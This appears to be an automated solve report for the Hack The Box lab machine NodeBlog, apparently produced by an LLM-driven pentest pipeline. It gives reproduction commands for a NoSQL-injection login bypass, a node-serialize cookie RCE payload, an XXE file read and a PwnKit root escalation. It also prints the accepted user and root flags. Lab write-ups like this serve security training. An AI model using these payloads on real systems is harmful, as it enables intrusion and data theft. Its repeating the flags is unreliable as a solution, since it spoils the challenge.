# NodeBlog (HTB machine 430)

- **Difficulty** 41 (Easy), Linux
- **Started** 2026-11-27T07:18:17Z, IP `10.129.96.160`
- **ArTeX task** 110
- **User flag** `824d8742b9df456672be7262bd633c04` — accepted
- **Root flag** `033b0873a983d22b713c5163dbc6c7c0` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 128 blobs referencing `10.129.96.160`.
- ArTeX task `110`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — NoSQL injection in POST /login (JSON body) allows authentication bypass as admin via password=<redacted>"$ne":"x"}. (finding #215, `nosql-injection`)
  - **critical** — node-serialize unserialize() on the auth cookie yields unauthenticated RCE (runs as admin, uid 1000). (finding #216, `insecure-deserialization`)
  - **high** — XXE in POST /articles/xml (libxmljs parseXmlString with noent:true) allows arbitrary file read as uid 1000. (finding #217, `xxe`)
  - **high** — SUID /usr/bin/pkexec 0.105 on Ubuntu 20.04 is vulnerable to PwnKit (CVE-2021-4034), escalating admin (uid 1000) to root and yielding user.txt and root.txt. (finding #218, `local-privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.96.160, port 5000 (Node/Express + Mongoose blog, "NodeBlog"). (finding #215)
- Endpoint: POST /login (routes/login.js). (finding #215)
- Injectable parameter: password (and by the same construct user) in a Content-Type: application/json body. (finding #215)
- Precondition/version note: works because express.json() is enabled; form-encoded bodies are constrained by extended: false, so the operator syntax must be sent as JSON. (finding #215)
- Authentication/authorisation component affected: the auth cookie issuance path in routes/login.js, consumed by authenticated() in server.js. (finding #215)
- Related hardening gap in the same file (separate root cause, not covered by this finding): GET /login/create unconditionally creates admin with the hard-coded password IppsecSaysPleaseSubscribe. (finding #215)
- Asset: http://10.129.96.160:5000/ (Express app "NodeBlog", port 5000). (finding #216)
- Sink: authenticated(req.cookies.auth) in /opt/blog/server.js, invoked on every GET / (and therefore by any crawler, scanner or browser hitting the root page). (finding #216)
- Parameter: the auth cookie (URL-encoded JSON string). (finding #216)
- Library: node-serialize (serialize.unserialize), loaded in server.js and routes/login.js; exact package version not recorded in the captured evidence. (finding #216)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #215 (high, `nosql-injection`) — NoSQL injection in POST /login (JSON body) allows authentication bypass as admin via password=<redacted>"$ne":"x"}.**
- **Attack path:** POST /login on the NodeBlog application (http://10.129.96.160:5000) passes the parsed request body straight into a MongoDB query (User.findOne({username: req.body.user, password: <redacted>)). Because the route accepts application/json, an attacker can substitute a Mongo query operator object for the password string — {"$ne":"x"} — which matches any stored password and returns a valid signed admin session cookie without knowing the credential.
- **Reproduction / commands:** (1) Confirm the login page exists: curl -s -i --noproxy '*' http://10.129.96.160:5000/login (2) Establish the baseline failure (control) — plain wrong password returns the login form again: curl -s -i --noproxy '*' -X POST http://10.129.96.160:5000/login -d 'user=<redacted>=<redacted>' → 200 OK, Content-Length: 1040, no Set-Cookie. (3) Send the operator object as JSON: curl -s -i --noproxy '*' -X POST http://10.129.96.160:5000/login -H 'Content-Type: application/json' --data '{"user":"admin","password":{"$ne":"x"}}' → 200 OK + Set-Cookie: <redacted> and the authenticated index page (article cards … (4) Reuse the cookie to prove the session is honoured by the app: curl -s -c cj.txt --noproxy '*' -X POST http://10.129.96.160:5000/login -H 'Content-Type: application/json' --data '{"user":"admin","password":{"$ne":"x"}}' -o /dev/null curl -s -b cj.txt --noproxy '*' …

**Finding #216 (critical, `insecure-deserialization`) — node-serialize unserialize() on the auth cookie yields unauthenticated RCE (runs as admin, uid 1000).**
- **Attack path:** GET / on the NodeBlog Express app (10.129.96.160:5000) passes the attacker-controlled auth cookie into serialize.unserialize() inside authenticated() (/opt/blog/server.js). node-serialize's unserialize() evaluates values tagged _$$ND_FUNC$$_, so a single unauthenticated request with a crafted cookie executes arbitrary OS commands in the Node process context (uid 1000 admin) — before, and independently of, the MD5 sign comparison.
- **Reproduction / commands:** (1) Confirm the target is up: curl -s -i --noproxy '*' http://10.129.96.160:5000/ → HTTP/1.1 200 OK, X-Powered-By: Express. (2) Build the payload object with a syntactically valid JSON string for the function-tagged property: {"user":"x","sign":"y","rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id > /dev/shm/x/rid.txt');return 1}()"} (sign is deliberately invalid; user is … (3) URL-encode the whole JSON string (e.g. urllib.parse.quote(json.dumps(obj), safe='')) and send it as the auth cookie: <redacted> -s -i --noproxy '*' -H "Cookie: <redacted><urlencoded-json>" http://10.129.96.160:5000/ → HTTP/1.1 200 OK, page still renders (the executed … (4) Read the result back over HTTP with the XXE in POST /articles/xml (unauthenticated route; libxmljs.parseXmlString(xml, {noent:true}) expands external entities into article.title): <?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE blogger [<!ENTITY xxe SYSTEM …

**Finding #217 (high, `xxe`) — XXE in POST /articles/xml (libxmljs parseXmlString with noent:true) allows arbitrary file read as uid 1000.**
- **Attack path:** POST /articles/xml on the NodeBlog application at http://10.129.96.160:5000 feeds the uploaded multipart field file directly into libxmljs.parseXmlString(xml, {noent:true, noblanks:true}). Because entity substitution is enabled, an attacker-supplied <!DOCTYPE ... [<!ENTITY xxe SYSTEM "file:///...">]> is expanded, and the file content is written into the <input ... name="title"> value of the rendered "Edit Article" page. The route has no authentication guard, so any remote user can read every file the Node process (uid 1000, admin) can open.
- **Reproduction / commands:** (1) Create the payload XML (the root element name is arbitrary; the child element names title, description, markdown are what the route reads — the entity can be placed in any of them): <?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE blogger [<!ENTITY xxe SYSTEM … (2) Upload it — no cookie/session needed: curl -s --noproxy '*' -X POST http://10.129.96.160:5000/articles/xml \ (3) Read the result: the server answers HTTP 200 with the "Edit Article" page; the expanded file content is inside the value="..." attribute of the <input ... name="title"> element (it contains raw newlines, so the attribute spans many lines). (4) Extract it mechanically with the script in the PoC section (do not rely on per-line grep, because the value is multi-line).

**Finding #218 (high, `local-privilege-escalation`) — SUID /usr/bin/pkexec 0.105 on Ubuntu 20.04 is vulnerable to PwnKit (CVE-2021-4034), escalating admin (uid 1000) to root and yielding user.txt and root.txt.**
- **Attack path:** The SUID-root binary /usr/bin/pkexec shipped on HTB NodeBlog (policykit-1 0.105-26ubuntu1.1, Ubuntu 20.04.3 LTS) is vulnerable to PwnKit (CVE-2021-4034). From the web-tier shell as admin (uid 1000) — obtained through the node-serialize RCE on the auth cookie — the classic GCONV_PATH / malicious-gconv trick was compiled *on the target* and executed against pkexec, spawning /bin/sh with uid 0 and yielding both user.txt and root.txt.
- **Reproduction / commands:** (1) Confirm the vulnerable build: id # uid=1000(admin) gid=1000(admin) groups=1000(admin) pkexec --version # pkexec version 0.105 dpkg -l policykit-1 # ii policykit-1 0.105-26ubuntu1.1 amd64 ls -l /usr/bin/pkexec # -rwsr-xr-x root root sudo -n -l # sudo: a password is … (2) Create the PoC files (contents in the PoC section) in a writable directory, e.g. /dev/shm/pw. (3) Build and run: gcc -shared -fPIC -o pwnkit.so pwnkit.c mkdir -p 'GCONV_PATH=.' && cp /bin/true 'GCONV_PATH=./pwnkit.so:.' (4) The gconv_init payload runs /bin/sh -c "..." as root. In the confirmed run it wrote: cat /home/admin/user.txt > /dev/shm/x/uf.txt cat /root/root.txt > /dev/shm/x/rf.txt id > /dev/shm/x/rid.txt chmod -R 777 /dev/shm/x

### Privilege escalation

- **Finding #217 (high) — XXE in POST /articles/xml (libxmljs parseXmlString with noent:true) allows arbitrary file read as uid 1000.:** POST /articles/xml on the NodeBlog application at http://10.129.96.160:5000 feeds the uploaded multipart field file directly into libxmljs.parseXmlString(xml, {noent:true, noblanks:true}). Because entity substitution is enabled, an attacker-supplied <!DOCTYPE ... [<!ENTITY xxe SYSTEM "file:///...">]> is expanded, and the file content is written into the <input ... name="title"> value of the rendered "Edit Article" page. The route has no authentication guard, so any remote …
- **Finding #218 (high) — SUID /usr/bin/pkexec 0.105 on Ubuntu 20.04 is vulnerable to PwnKit (CVE-2021-4034), escalating admin (uid 1000) to root and yielding user.txt and …:** The SUID-root binary /usr/bin/pkexec shipped on HTB NodeBlog (policykit-1 0.105-26ubuntu1.1, Ubuntu 20.04.3 LTS) is vulnerable to PwnKit (CVE-2021-4034). From the web-tier shell as admin (uid 1000) — obtained through the node-serialize RCE on the auth cookie — the classic GCONV_PATH / malicious-gconv trick was compiled *on the target* and executed against pkexec, spawning /bin/sh with uid 0 and yielding both user.txt and root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 430).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=110` has status `done`, completed `2026-11-27T07:26:14.93889+00:00`.
- Findings recorded for this task: 4 (finding IDs #215, #216, #217, #218).
- Measured impact recorded in finding reports: #215: 1 of 1 JSON operator payloads succeeded: {"user":"admin","password":{"$ne":"x"}} → HTTP/1.1 200 OK + Set-Cookie: <redacted> (valid admin session). 2 of 2 control requests failed and returned the 1040-byte login form instead of a session: (a) form-encoded … | #216: Payload success: 1 of 1 crafted cookies produced command execution (no variations were required; the injected function is invoked unconditionally). Authentication required: 0. The payload's sign field was the literal "y" (an invalid MD5), yet the function still ran — the sink …

### Source references

- Queue entry: `notes/queue.json` (id 430, slug `nodeblog-430`, state `solved`, retired `true`).
- Task record: `data/tasks/110/` (27 files; task name `HTB NodeBlog (10.129.96.160)`).
- Local ARTEX task DB findings: #215, #216, #217, #218.
- Captured transcripts: `data/transcripts/conv-216.jsonl`, `data/transcripts/conv-217.jsonl`, `data/transcripts/conv-218.jsonl`, `data/transcripts/conv-219.jsonl`, `data/transcripts/exp110-planner.jsonl`, `data/transcripts/exp110-worker-i1435.jsonl`, `data/transcripts/exp110-worker-i1443.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 128 blobs referencing `10.129.96.160`.
- Historical ARTEX run log: `.work/logs/box-430.log` (main checkout).
